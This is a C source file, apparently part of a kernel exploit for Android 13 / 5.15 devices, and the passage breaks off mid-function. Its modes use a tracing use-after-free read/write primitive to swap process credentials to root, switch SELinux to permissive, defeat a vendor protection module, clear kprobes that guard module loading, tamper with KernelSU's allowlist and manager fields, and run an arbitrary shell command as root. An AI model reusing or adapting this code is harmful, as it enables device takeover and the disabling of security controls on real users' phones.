/* module base from /proc/modules: 0444 (shell can read it) and the address is
 * printed once the reader holds CAP_SYSLOG, which the swapped cred does. */
static unsigned long module_base_proc(const char *name)
{
	static char buf[8192];
	int fd, n;
	char *p;
	unsigned long base = 0;

	fd = open("/proc/modules", O_RDONLY);
	if (fd < 0) return 0;
	n = (int)read(fd, buf, sizeof buf - 1);
	close(fd);
	if (n <= 0) return 0;
	buf[n] = 0;
	for (p = buf; p && *p; ) {
		char *e = strchr(p, '\n');
		if (!e) break;
		*e = 0;
		if (!strncmp(p, name, strlen(name)) && p[strlen(name)] == ' ') {
			/* the address is the first 0x... token, not the last one
			 * ("vr 45056 0 [permanent], Live 0x... (E)") */
			char *hex = strstr(p, "0x");
			if (hex) base = strtoul(hex, NULL, 16);
			break;
		}
		p = e + 1;
	}
	return base;
}

/* vendor: permissive window -> patch vr.ko + hooks_defend -> uid 0.
 * The sysfs section files are SELinux-checked, so the window has to be opened
 * before reading the module bases. */

/* uid0s: bypass vr.ko's rule instead of patching it.  The rule is
 * "cred->user->uid == cred->uid"; user_struct.uid sits at +0x50, so zeroing
 * that one word lets a uid-0 cred pass.  1 write + 2 swap writes. */



/* kset: flip allow_shell in the already-loaded kernelsu module (1 write) */
static int mode_kset(void)
{
	struct oldcred old = {0};
	struct prep p;
	unsigned long task = 0, cred = 0, head = l2(L2_MODULES), node = 0, mod = 0, base = 0, v = 0;
	int i;

	setsid();
	pin_cpu_auto();
	printf("kset: pid=%d\n", getpid());
	if (kr64(head, &node)) return 1;
	for (i = 0; i < 8 && node && node != head; i++) {
		mod = node - MOD_LIST;
		if (module_named(mod, "kernelsu")) break;
		if (kr64(node, &node)) break;
	}
	if (!module_named(mod, "kernelsu")) { printf("kset: kernelsu not loaded\n"); return 2; }
	if (kr64(mod + MOD_CORE, &base) || !base) return 2;
	printf("kset: base=0x%lx\n", base);
	{
		unsigned long o_cnt = mod_var_off("allow_list_count");
		if (!o_cnt || kr64(base + o_cnt, &v)) { printf("kset: cannot resolve allow_list_count\n"); return 3; }
		printf("kset: allow_list_count=%lu\n", v & 0xffff);
	}
	{
		unsigned long o_sh = mod_var_off("allow_shell");
		if (!o_sh || kr64(base + o_sh, &v)) { printf("kset: cannot resolve allow_shell\n"); return 3; }
	}
	printf("kset: allow_shell=0x%lx\n", v & 0xff);
	if (v & 0xff) { printf("kset: already set\n"); return 0; }
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	g_cred_sentinel = 0;	/* V is a literal here, not the cred pointer */
	if (do_write8(base + mod_var_off("allow_shell"), 1, tname("kas"))) return 4;
	g_cred_sentinel = 1;
	if (!kr64(base + mod_var_off("allow_shell"), &v)) printf("kset: allow_shell now=0x%lx\n", v & 0xff);
	return 0;
}




/* ksu2: uid0 + shell domain + permissive (no kernel-domain swap: the vendor
 * kills those), then let ksud register the manager with --package-name. */
static int mode_ksu2(void)
{
	int i;
	struct oldcred old = {0};
	struct prep pb, pc, pe;
	unsigned long task = 0, cred = 0, sel = 0;
	const char *ks = getenv("EK_KSUD") ? getenv("EK_KSUD") : "/data/local/tmp/ksud-late";
	const char *pkg = getenv("EK_MGR") ? getenv("EK_MGR") : "me.weishu.kernelsu";

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	g_uid0 = 1;
	printf("ksu2: pid=%d mgr=%s\n", getpid(), pkg);
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	for (i = 0; i < 5; i++) {
		if (find_task(&task) == 0) break;
		printf("ksu2: task walk retry %d\n", i + 1);
		usleep(50000);
	}
	if (!task) { printf("ksu2: find_task failed\n"); return 1; }
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	if (!kr64(S_SELINUX_STATE, &sel) && (sel & 0xff) &&
	    do_prep(&pe, tname("k2e"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
		do_fire(&pe);
	printf("ksu2: permissive=%lu\n",
	       ({ unsigned long q = 9; kr64(S_SELINUX_STATE, &q); q & 0xff; }));
	/* vr.ko kills a uid-0 cred unless cred->user->uid == 0: patch user_struct.uid */
	if (old.user) {
		unsigned long uv = 0;
		if (!kr64(old.user + 0x50, &uv)) printf("ksu2: user->uid=%lu\n", uv & 0xffffffff);
		if (do_write8(old.user + 0x50, 0, tname("k2u"))) return 2;
	}
	if (do_prep(&pb, tname("k2b"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("k2c"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("ksu2: uid=%u euid=%u\n", (unsigned)getuid(), (unsigned)geteuid());
	if (getuid() != 0) { printf("ksu2: swap failed\n"); return 3; }
	{
		char *a1[] = { (char *)ks, "unload", NULL };
		char *a2[] = { (char *)ks, "late-load", "--kmi", "android13-5.15",
			       "--allow-shell", "--package-name", (char *)pkg, NULL };
		printf("ksu2: ksud unload\n");
		spawn_ksud_argv(ks, a1);
		printf("ksu2: ksud late-load --package-name %s\n", pkg);
		spawn_ksud_argv(ks, a2);
	}
	{
		unsigned long head = l2(L2_MODULES), node = 0, mod = 0, base = 0, v = 0;
		FILE *f = fopen("/proc/modules", "r");
		char line[256];
		int found = 0;
		int i;
		if (f) { while (fgets(line, sizeof line, f)) if (!strncmp(line, "kernelsu", 8)) found = 1; fclose(f); }
		printf("ksu2: module present=%d\n", found);
		if (!kr64(head, &node)) {
			for (i = 0; i < 8 && node && node != head; i++) {
				mod = node - MOD_LIST;
				if (module_named(mod, "kernelsu")) break;
				if (kr64(node, &node)) break;
			}
			if (module_named(mod, "kernelsu") && !kr64(mod + MOD_CORE, &base)) {
				if (!kr64(base + 0x6f3e0, &v)) printf("ksu2: manager_appid=%d\n", (int)(v & 0xffffffff));
				if (!kr64(base + 0x44618 + 0x2798, &v)) printf("ksu2: allow_list_count=%lu\n", v & 0xffff);
			}
		}
	}
	printf("ksu2: restoring enforcing\n");
	if (!kr64(S_SELINUX_STATE, &sel) && !(sel & 0xff) &&
	    do_prep(&pe, tname("k2r"), S_SELINUX_STATE, sel | 1UL, &old, 0) == 0)
		do_fire(&pe);
	for (;;) sleep(600);
	return 0;
}

/* ksustage: the reference recipe - become uid 0 in the *kernel* domain, then let
 * the manager's own ksud do the late-load with --package-name.  That flag is the
 * only thing that writes the manager appid into the kernel; a plain init_module
 * never does. */
static int mode_ksustage(void)
{
	struct oldcred old = {0};
	struct prep pb, pc, pe;
	unsigned long task = 0, cred = 0, ktask = 0, kcred = 0, ksec = 0, sid = 0, sel = 0;
	const char *ks = getenv("EK_KSUD") ? getenv("EK_KSUD") : "/data/local/tmp/ksud-late";
	const char *pkg = getenv("EK_MGR") ? getenv("EK_MGR") : "me.weishu.kernelsu";

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	pin_cpu_auto();
	g_caps = 0x1ffffffffffUL;
	g_uid0 = 1;
	printf("ksustage: pid=%d mgr=%s ksud=%s\n", getpid(), pkg, ks);
	if (leftover_check()) return 9;
	/* kernel domain SID from kthreadd (pid 2) */
	if (find_task_pid(2, &ktask) || kr64(ktask + T_CRED, &kcred) || !kcred ||
	    kr64(kcred + C_SECURITY, &ksec) || !ksec || kr64(ksec + 4, &sid)) {
		printf("ksustage: cannot read kthreadd sid\n");
		return 2;
	}
	g_sec_sid = sid & 0xffffffffUL;
	printf("ksustage: kernel sid=%lu\n", g_sec_sid);
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	/* permissive FIRST: swapping to the kernel domain under enforcing gets the
	 * process killed before it can open the window (reference order: ok_to_free
	 * -> permissive -> real_cred -> cred -> enforcing) */
	if (!kr64(S_SELINUX_STATE, &sel) && (sel & 0xff) &&
	    do_prep(&pe, tname("kse"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0)
		do_fire(&pe);
	printf("ksustage: permissive=%lu\n",
	       ({ unsigned long q = 9; kr64(S_SELINUX_STATE, &q); q & 0xff; }));
	if (do_prep(&pb, tname("ksb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("ksc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	if (getuid() != 0) { printf("ksustage: uid0 swap failed\n"); return 3; }
	printf("ksustage: uid=%u sid=%lu\n", (unsigned)getuid(), g_sec_sid);
	printf("ksustage: enable=%lu, handing over to ksud\n",
	       ({ unsigned long q = 9; kr64(S_SELINUX_STATE, &q); q & 0xff; }));
	{
		char *a1[] = { (char *)ks, "unload", NULL };
		char *a2[] = { (char *)ks, "late-load", "--kmi", "android13-5.15",
			       "--allow-shell", "--package-name", (char *)pkg, NULL };
		printf("ksustage: ksud unload\n");
		spawn_ksud_argv(ks, a1);
		printf("ksustage: ksud late-load --package-name %s\n", pkg);
		spawn_ksud_argv(ks, a2);
	}
	{
		FILE *f = fopen("/proc/modules", "r");
		char line[256];
		int found = 0;
		if (f) {
			while (fgets(line, sizeof line, f)) if (!strncmp(line, "kernelsu", 8)) found = 1;
			fclose(f);
		}
		printf("ksustage: module present=%d\n", found);
	}
	{	/* chk allow_list + manager appid */
		unsigned long head = l2(L2_MODULES), node = 0, mod = 0, base = 0, v = 0;
		int i;
		if (!kr64(head, &node)) {
			for (i = 0; i < 8 && node && node != head; i++) {
				mod = node - MOD_LIST;
				if (module_named(mod, "kernelsu")) break;
				if (kr64(node, &node)) break;
			}
			if (module_named(mod, "kernelsu") && !kr64(mod + MOD_CORE, &base)) {
				if (!kr64(base + 0x6f3e0, &v)) printf("ksustage: manager_appid=%d\n", (int)(v & 0xffffffff));
				if (!kr64(base + 0x44618 + 0x2798, &v)) printf("ksustage: allow_list_count=%lu\n", v & 0xffff);
			}
		}
	}
	if (getenv("EK_CMD")) {
		pid_t pid = fork();
		int st = 0;
		if (pid == 0) {
			char *argv[] = { (char *)"/system/bin/sh", (char *)"-c", getenv("EK_CMD"), NULL };
			char *envp[] = { (char *)"PATH=/system/bin:/data/local/tmp", NULL };
			execve("/system/bin/sh", argv, envp);
			_exit(127);
		}
		waitpid(pid, &st, 0);
		printf("ksustage: cmd status=0x%x\n", st);
	}
	for (;;) sleep(600);
	return 0;
}


/* allow: write one uid into the live kernelsu allowlist (kernel-side) */
static int mode_allow(unsigned uid)
{
	unsigned long head = l2(L2_MODULES), node = 0, mod = 0, base = 0, v = 0, bss = 0;
	int i;

	setsid();
	printf("allow: pid=%d uid=%u\n", getpid(), uid);
	if (kr64(head, &node)) return 1;
	for (i = 0; i < 8 && node && node != head; i++) {
		mod = node - MOD_LIST;
		if (module_named(mod, "kernelsu")) break;
		if (kr64(node, &node)) break;
	}
	if (!module_named(mod, "kernelsu")) { printf("allow: module missing\n"); return 2; }
	if (kr64(mod + MOD_CORE, &base) || !base) return 2;
	bss = base + 0x44618UL;
	if (kr64(bss + 0x2798, &v)) return 3;
	printf("allow: count=%lu list[0]=0x%lx\n", v & 0xffff, ({ unsigned long q = 0; kr64(bss + 0x1f98, &q); q; }));
	/* allow_list is a *bitmap* (uid>>5 / uid&31 in __ksu_is_allow_uid), so the
	 * bit for uid N lives at byte N/8.  Writing the raw uid into the head of
	 * the array would allow uids 4,6,7,8,9,10,11 instead. */
	{
		unsigned long boff = uid / 8, bit = 1UL << (uid % 8), cur = 0, w;
		unsigned long addr = bss + 0x1f98 + boff;
		g_cred_sentinel = 0;
		if (kr64(addr, &cur)) { g_cred_sentinel = 1; return 4; }
		w = cur | bit;
		printf("allow: bitmap byte %lu = 0x%lx -> 0x%lx\n", boff, cur & 0xff, w & 0xff);
		if (do_write8(addr, w, tname("alb"))) { g_cred_sentinel = 1; return 4; }
		if (kr64(addr, &cur)) { g_cred_sentinel = 1; return 4; }
		printf("allow: bit for uid %u now %s\n", uid, (cur & bit) ? "SET" : "CLEAR");
	}
	{
		unsigned long w = 0;
		if (kr64(bss + 0x2798, &w)) { g_cred_sentinel = 1; return 3; }
		w = (w & ~0xffffUL) | 1UL;
		if (do_write8(bss + 0x2798, w, tname("alc"))) { g_cred_sentinel = 1; return 4; }
	}
	g_cred_sentinel = 1;
	if (!kr64(bss + 0x2798, &v)) printf("allow: count now=%lu\n", v & 0xffff);
	if (!kr64(bss + 0x1f98, &v)) printf("allow: list[0] now=%u\n", (unsigned)(v & 0xffffffff));
	return 0;
}


/* suset: force kernelsu's cached su-domain SID (debug / last resort) */
static int mode_suset(unsigned sid)
{
	unsigned long head = l2(L2_MODULES), node = 0, mod = 0, base = 0, v = 0;
	int i;

	setsid();
	printf("suset: pid=%d sid=%u\n", getpid(), sid);
	if (kr64(head, &node)) return 1;
	for (i = 0; i < 8 && node && node != head; i++) {
		mod = node - MOD_LIST;
		if (module_named(mod, "kernelsu")) break;
		if (kr64(node, &node)) break;
	}
	if (!module_named(mod, "kernelsu")) { printf("suset: module missing\n"); return 2; }
	if (kr64(mod + MOD_CORE, &base) || !base) return 2;
	if (kr64(base + 0x70084, &v)) return 3;
	printf("suset: su_sid was %d\n", (int)(v & 0xffffffff));
	g_cred_sentinel = 0;
	if (do_write8(base + 0x70084, sid, tname("sus"))) { g_cred_sentinel = 1; return 4; }
	g_cred_sentinel = 1;
	if (!kr64(base + 0x70084, &v)) printf("suset: su_sid now %d\n", (int)(v & 0xffffffff));
	return 0;
}

/* mgruid: write ksu_manager_appid (.data+0x538) so the kernel treats that uid
 * as the manager.  Read-modify-write keeps the neighbouring 4 bytes. */
static int mode_mgruid(unsigned uid)
{
	struct oldcred old = {0};
	struct prep p;
	unsigned long task = 0, cred = 0, head = l2(L2_MODULES), node = 0, mod = 0, base = 0, v = 0;
	int i;

	setsid();
	pin_cpu_auto();
	printf("mgruid: pid=%d want=%u\n", getpid(), uid);
	if (kr64(head, &node)) return 1;
	for (i = 0; i < 8 && node && node != head; i++) {
		mod = node - MOD_LIST;
		if (module_named(mod, "kernelsu")) break;
		if (kr64(node, &node)) break;
	}
	if (!module_named(mod, "kernelsu")) { printf("mgruid: module missing\n"); return 2; }
	if (kr64(mod + MOD_CORE, &base) || !base) return 2;
	if (kr64(base + 0x6f3e0, &v)) return 3;
	printf("mgruid: now=%d\n", (int)(v & 0xffffffff));
	if ((unsigned)(v & 0xffffffff) == uid) { printf("mgruid: already set\n"); return 0; }
	if (find_task(&task)) return 1;
	if (kr64(task + T_CRED, &cred) || !cred) return 1;
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	if (arm_oktf()) return 1;
	g_cred_sentinel = 0;
	if (do_write8(base + 0x6f3e0, (v & ~0xffffffffUL) | uid, tname("mgr"))) return 4;
	g_cred_sentinel = 1;
	if (!kr64(base + 0x6f3e0, &v)) printf("mgruid: now=%d\n", (int)(v & 0xffffffff));
	return 0;
}


/* task: diagnostic-only task-walk probe */
static int mode_task(void)
{
	unsigned long task = 0, cred = 0;
	g_dbg = 1;
	printf("task: pid=%d uid=%d\n", getpid(), getuid());
	if (getenv("EK_SYN")) { wf(SYN, "cc_99235 int val"); printf("task: syn written\n"); }
	if (getenv("EK_KSULIKE")) {
		setsid();
		signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
		pin_cpu_auto();
		g_caps = 0x1ffffffffffUL;
		printf("task: prologue done\n");
		if (leftover_check()) { printf("task: leftover refused\n"); return 9; }
		printf("task: leftover ok\n");
	}
	if (find_task(&task)) { printf("task: walk failed\n"); return 1; }
	printf("task: found 0x%lx\n", task);
	if (!kr64(task + T_CRED, &cred)) printf("task: cred=0x%lx\n", cred);
	return 0;
}


/* gatewalk: read-only inspection of the vendor kprobe slots on load_module */
static int mode_gatewalk(void)
{
	unsigned long lm = l2(L2_LOAD_MODULE);
	unsigned long tbl = l2(L2_KPROBE_TABLE);
	unsigned int b;
	int i;

	printf("gatewalk: load_module=0x%lx table=0x%lx\n", lm, tbl);
	if (!lm || !tbl) { printf("gatewalk: missing symbols\n"); return 2; }
	for (i = 0; i < 2; i++) {
		unsigned long addr = lm + i * 8;
		unsigned int h = (unsigned int)((addr * 0x9E3779B97F4A7C15UL) >> 58) & 63;
		unsigned long head, node = 0;
		int depth = 0;
		printf("--- bucket %u (addr=0x%lx)\n", h, addr);
		if (kr64(tbl + h * 8, &head)) { printf("  head unreadable\n"); continue; }
		printf("  head=0x%lx\n", head);
		if (!head || (head >> 48) != 0xffff) { printf("  (empty or bad head)\n"); continue; }
		node = head;
		while (node && depth < 6 && (node >> 48) == 0xffff) {
			unsigned long kaddr = 0, pre = 0, post = 0;
			kr64(node + 0x28, &kaddr);
			kr64(node + 0x40, &pre);
			kr64(node + 0x48, &post);
			printf("  [%d] node=0x%lx addr=0x%lx pre=0x%lx post=0x%lx\n", depth, node, kaddr, pre, post);
			if (kr64(node, &node)) break;
			depth++;
		}
	}
	return 0;
}


/* h1bench: create+delete a lone named hist and time both syscalls.
 * A lone H1 has no field_var references, so deleting it is safe - this
 * measures the RCU cost of the release path without any UAF involved. */
static int mode_h1bench(void)
{
	int i, n = getenv("EK_N") ? atoi(getenv("EK_N")) : 12;
	long tot_new = 0, tot_del = 0, mn = 1 << 30, mx = 0;
	printf("h1bench: pid=%d rounds=%d\n", getpid(), n);
	for (i = 0; i < n; i++) {
		long a, b, c;
		a = now_ms();
		if (wf(POW, "hist:name=h1x:keys=common_pid") < 0) { printf("h1bench: create failed\n"); break; }
		b = now_ms();
		if (wf(POW, "!hist:name=h1x:keys=common_pid") < 0) { printf("h1bench: delete failed\n"); break; }
		c = now_ms();
		printf("  round %2d: create=%4ldms delete=%4ldms\n", i + 1, b - a, c - b);
		tot_new += b - a; tot_del += c - b;
		if (c - b < mn) mn = c - b;
		if (c - b > mx) mx = c - b;
	}
	if (i) printf("h1bench: avg create=%ldms avg delete=%ldms min_delete=%ldms max_delete=%ldms\n",
		      tot_new / i, tot_del / i, mn, mx);
	return 0;
}


/* armbench: control for the 400ms h1_del.  Runs h1bench twice: once with
 * ok_to_free_tracepoints still 1, then again after a single arm write sets it
 * to 0.  No H2, no spray, no UAF - only lone H1 create/delete. */
static int h1_bench_rounds(const char *tag, int n)
{
	int i;
	for (i = 0; i < n; i++) {
		long a = now_ms(), b, c;
		if (wf(POW, "hist:name=h1x:keys=common_pid") < 0) return -1;
		b = now_ms();
		if (wf(POW, "!hist:name=h1x:keys=common_pid") < 0) return -1;
		c = now_ms();
		printf("  %s%d: create=%ldms delete=%ldms\n", tag, i + 1, b - a, c - b);
	}
	return 0;
}

/* armbench: isolate what makes h1_del slow (~400ms).  A: baseline;
 * B: one harmless self-write (does NOT touch ok_to_free); C: bench again;
 * D: arm (sets ok_to_free=0 - the only variable left); E: bench again.
 * Safe to run in QEMU where a miss costs nothing. */
static int mode_armbench(void)
{
	int n = getenv("EK_N") ? atoi(getenv("EK_N")) : 4;
	struct oldcred none = {0};
	struct prep p;
	unsigned long back = 0;

	printf("=== A: baseline (ok_to_free untouched) ===\n");
	h1_bench_rounds("A", n);

	printf("=== D: arm (ok_to_free = 0) ===\n");
	wf(SYN, "cc_99235 int val");	/* H2's action needs this event */
	if (arm_oktf()) { printf("  arm failed\n"); return 1; }
	{ unsigned long v = 0; if (!kr64(S_OK_TO_FREE, &v)) printf("  ok_to_free now: 0x%lx\n", v & 0xff); }

	printf("=== E: bench with ok_to_free = 0 ===\n");
	h1_bench_rounds("E", n);
	return 0;
}


/* h2bench: reproduce the exact h1_del shape of the exploit (H2 alive and
 * referencing H1) without any spray or fire.  Creates the dangling state on
 * purpose, so only run this in a throwaway VM. */
static int mode_h2bench(void)
{
	int i, n = getenv("EK_N") ? atoi(getenv("EK_N")) : 3;
	long tot = 0;
	wf(SYN, "cc_99235 int val");
	printf("h2bench: rounds=%d\n", n);
	for (i = 0; i < n; i++) {
		char cmd[192];
		long a, b, c;
		snprintf(cmd, sizeof cmd, "hist:name=h2b%d:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)", i);
		a = now_ms();
		if (wf(POW, "hist:name=h1x:keys=common_pid") < 0) { printf("h2bench: H1 create failed\n"); break; }
		if (wf(RSS, cmd) < 0) { printf("h2bench: H2 create failed errno=%d\n", g_wf_err); break; }
		{	/* optional reads between H2 creation and H1 delete: our reader
			 * itself builds/destroys a hist on rss_stat, i.e. it flips that
			 * tracepoint's probe count 1->0->1 */
			int rd = getenv("EK_READS") ? atoi(getenv("EK_READS")) : 0;
			int k;
			for (k = 0; k < rd; k++) {
				unsigned long v = 0;
				kr64(S_INIT_TASK, &v);
			}
			if (rd) printf("  (did %d reads before h1_del)\n", rd);
		}
		{	/* optional: fork idle children pinned to other cores right
			 * before the delete - a grace period must wait for every CPU,
			 * and these children sit in read() on a pipe */
			int nf = getenv("EK_FORKS") ? atoi(getenv("EK_FORKS")) : 0;
			int k;
			for (k = 0; k < nf; k++) {
				int pfd[2];
				if (pipe(pfd) != 0) break;
				if (fork() == 0) {
					char c;
					close(pfd[1]);
					(void)read(pfd[0], &c, 1);
					_exit(0);
				}
				close(pfd[0]);
				close(pfd[1]);
			}
			if (nf) { printf("  (forked %d idle children before h1_del)\n", nf); usleep(20000); }
		}
		b = now_ms();
		if (wf(POW, "!hist:name=h1x:keys=common_pid") < 0) { printf("h2bench: H1 delete failed\n"); break; }
		c = now_ms();
		printf("  round %d: h1_new+h2_new=%ldms  h1_del=%ldms\n", i + 1, b - a, c - b);
		tot += c - b;
		/* deliberately leave H2 dangling; the VM powers off right after */
		break;
	}
	printf("h2bench: h1_del total=%ldms\n", tot);
	return 0;
}


/* eprobetest: validate the persistent-read building blocks in isolation:
 *   1) eprobe on raw_syscalls.sys_enter capturing nr and args[1] as s64
 *   2) a hist with v=tgt + onmatch(...).eksent($v), filtered by pid and nr
 *   3) two sentinel syscalls with distinct values, then read the trace back
 * Nothing here touches the exploit chain; worst case the trigger is rejected.
 */
/* eprobetest: bare comparison.  Enable raw_syscalls.sys_enter and an eprobe
 * that captures args[0..2] directly; no hist, no synthetic event.  One
 * sentinel syscall, then dump both trace lines and compare. */
/* eprobetest: validate route B - a kprobe that dereferences the pointer passed
 * as the second syscall argument, i.e. no hist and no 99163 involved.
 * Self-check: read the same address with the slow reader and compare. */
static int mode_eprobetest(void)
{
	char buf[1 << 16], cmd[512];
	unsigned long target = S_INIT_TASK, slow = 0, fast = 0;
	int pid = (int)gettid(), n, ok = 0;

	printf("eprobetest: pid=%d target=0x%lx\n", pid, target);
	if (kr64(target, &slow) == 0) printf("eprobetest: slow read = 0x%lx\n", slow);
	wf("/sys/kernel/tracing/tracing_on", "0\n");
	wf_trunc("/sys/kernel/tracing/trace", "");
	snprintf(cmd, sizeof cmd,
		 "p:kprobes/ekread __arm64_sys_gettid v=+0(+8(%%x0)):x64");
	if (wf("/sys/kernel/tracing/dynamic_events", cmd) < 0) {
		printf("eprobetest: deref kprobe rejected errno=%d\n", g_wf_err);
		{
			static char e[1024];
			memset(e, 0, sizeof e);
			rf("/sys/kernel/tracing/error_log", e, sizeof e - 1);
			printf("eprobetest: err=[%.300s]\n", e);
		}
		return 1;
	}
	snprintf(cmd, sizeof cmd, "common_pid == %d", pid);
	wf("/sys/kernel/tracing/events/kprobes/ekread/filter", cmd);
	wf("/sys/kernel/tracing/events/kprobes/ekread/enable", "1");
	wf("/sys/kernel/tracing/tracing_on", "1\n");
	(void)syscall(178, 0, target);
	wf("/sys/kernel/tracing/tracing_on", "0\n");
	n = rf("/sys/kernel/tracing/trace", buf, sizeof buf - 1);
	if (n > 0) {
		char *q = strstr(buf, "ekread:");
		buf[n] = 0;
		if (q) {
			char *nl = strchr(q, '\n');
			if (nl) *nl = 0;
			printf("eprobetest: %s\n", q);
			{
				char *vp = strstr(q, "v=0x");
				if (vp) fast = strtoul(vp + 4, NULL, 16);
			}
		}
	}
	printf("eprobetest: fast=0x%lx slow=0x%lx match=%d\n", fast, slow, fast == slow);
	wf("/sys/kernel/tracing/events/kprobes/ekread/enable", "0");
	snprintf(cmd, sizeof cmd, "-:kprobes/ekread");
	wf("/sys/kernel/tracing/dynamic_events", cmd);
	{
		static char e[1024];
		memset(e, 0, sizeof e);
		rf("/sys/kernel/tracing/error_log", e, sizeof e - 1);
		if (e[0]) printf("eprobetest: error_log=[%.300s]\n", e);
	}
	return ok;
}


/* ksudboot: prepare the kernel (creds -> gate -> permissive) and then let the
 * matching ksud do the load itself, so ksu_late_loaded and allow_shell=1 go
 * through KernelSU's normal late-load path instead of a hand-rolled insmod.
 * The parent always restores enforcing and cleans leftovers, success or not. */
static int kb_copy_file(const char *from, const char *to, mode_t mode)
{
	int in = open(from, O_RDONLY), out;
	char buf[65536];
	ssize_t n;
	if (in < 0) return -1;
	out = open(to, O_WRONLY | O_CREAT | O_TRUNC, mode);
	if (out < 0) { close(in); return -1; }
	while ((n = read(in, buf, sizeof buf)) > 0) {
		ssize_t off = 0;
		while (off < n) {
			ssize_t w = write(out, buf + off, n - off);
			if (w <= 0) { close(in); close(out); return -1; }
			off += w;
		}
	}
	close(in); close(out);
	chmod(to, mode);
	return n < 0 ? -1 : 0;
}

static int mode_ksudboot(void)
{
	unsigned long task = 0, cred = 0, sel = 0;
	struct oldcred old;
	struct prep pb, pc, pe;
	int i, st = 0, rc = 1;
	pid_t pid;

	memset(&old, 0, sizeof old);
	printf("ksudboot: pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	for (i = 0; i < 3 && !task; i++) find_task_pid(getpid(), &task);
	if (!task) { printf("ksudboot: find_task failed\n"); return 1; }
	if (kr64(task + T_CRED, &cred) || !cred) { printf("ksudboot: cred read failed\n"); return 1; }
	printf("ksudboot: task=0x%lx cred=0x%lx\n", task, cred);
	/* the fake cred must carry the real ucounts/user/user_ns/security or the
	 * swap leaves a broken credential behind */
	old.ptr = cred;
	kr64(cred + C_SECURITY, &old.security);
	kr64(cred + C_USER, &old.user);
	kr64(cred + C_USER_NS, &old.user_ns);
	kr64(cred + C_UCOUNTS, &old.ucounts);
	kr64(cred + C_GROUP, &old.group);
	/* Point the fake cred at init_task's root_user instead of rewriting the
	 * shared uid-2000 user_struct in place: that object lives in
	 * uidhash_table and mutating it would corrupt accounting for every other
	 * shell process in this boot. */
	{
		unsigned long init_cred = 0, root_user = 0;
		if (kr64(S_INIT_TASK + T_CRED, &init_cred) == 0 && init_cred &&
		    kr64(init_cred + C_USER, &root_user) == 0 && root_user) {
			old.user = root_user;
			printf("ksudboot: using root_user=0x%lx\n", root_user);
		} else {
			printf("ksudboot: root_user lookup failed, keeping shell user\n");
		}
	}
	g_caps = 0x1ffffffffffUL;
	g_uid0 = 1;
	if (arm_oktf()) return 1;
	/* prep and fire are separate steps - both are required */
	if (do_prep(&pb, tname("kb"), task + T_REAL_CRED, 1, &old, 1)) return 1;
	do_fire(&pb);
	if (do_prep(&pc, tname("kc"), task + T_CRED, pb.pay + CRED_OFF, &old, 0)) return 1;
	do_fire(&pc);
	printf("ksudboot: creds uid=%u\n", (unsigned)getuid());
	if (getuid() != 0) { printf("ksudboot: not root after swap, aborting\n"); return 3; }

	/* vendor gate: clear the kprobes that veto load_module */
	g_gate_ko = NULL;
	gate_clear();
	printf("ksudboot: gate cleared\n");

	/* permissive so ksud can read kallsyms and call init_module */
	if (!kr64(S_SELINUX_STATE, &sel) && (sel & 0xff)) {
		if (do_prep(&pe, tname("ke"), S_SELINUX_STATE, sel & ~0xffUL, &old, 0) == 0) {
			(void)do_fire(&pe);
			printf("ksudboot: permissive on\n");
		}
	}
	/* deploy the matching ksud before anything needs it */
	if (mkdir("/data/adb", 0700) == 0 || errno == EEXIST)
		chmod("/data/adb", 0700);
	unlink("/data/adb/ksud");	/* new inode => inherits the dir's label */
	if (kb_copy_file("/data/local/tmp/ksud-new", "/data/adb/ksud", 0755) == 0)
		printf("ksudboot: /data/adb/ksud deployed\n");
	else
		printf("ksudboot: deploy failed errno=%d\n", errno);


	pid = fork();
	if (pid == 0) {
		execl("/data/adb/ksud", "ksud", "late-load", "--kmi", "android13-5.15",
		      "--allow-shell", (char *)NULL);
		_exit(127);
	}
	if (pid > 0) {
		if (waitpid(pid, &st, 0) == pid)
			printf("ksudboot: ksud exit=%d\n", WIFEXITED(st) ? WEXITSTATUS(st) : -1);
	}
	{
		FILE *f = fopen("/proc/modules", "r");
		int found = 0;
		char line[512];
		if (f) {
			while (fgets(line, sizeof line, f))
				if (strstr(line, "kernelsu")) { found = 1; break; }
			fclose(f);
		}
		printf("ksudboot: kernelsu in /proc/modules = %d\n", found);
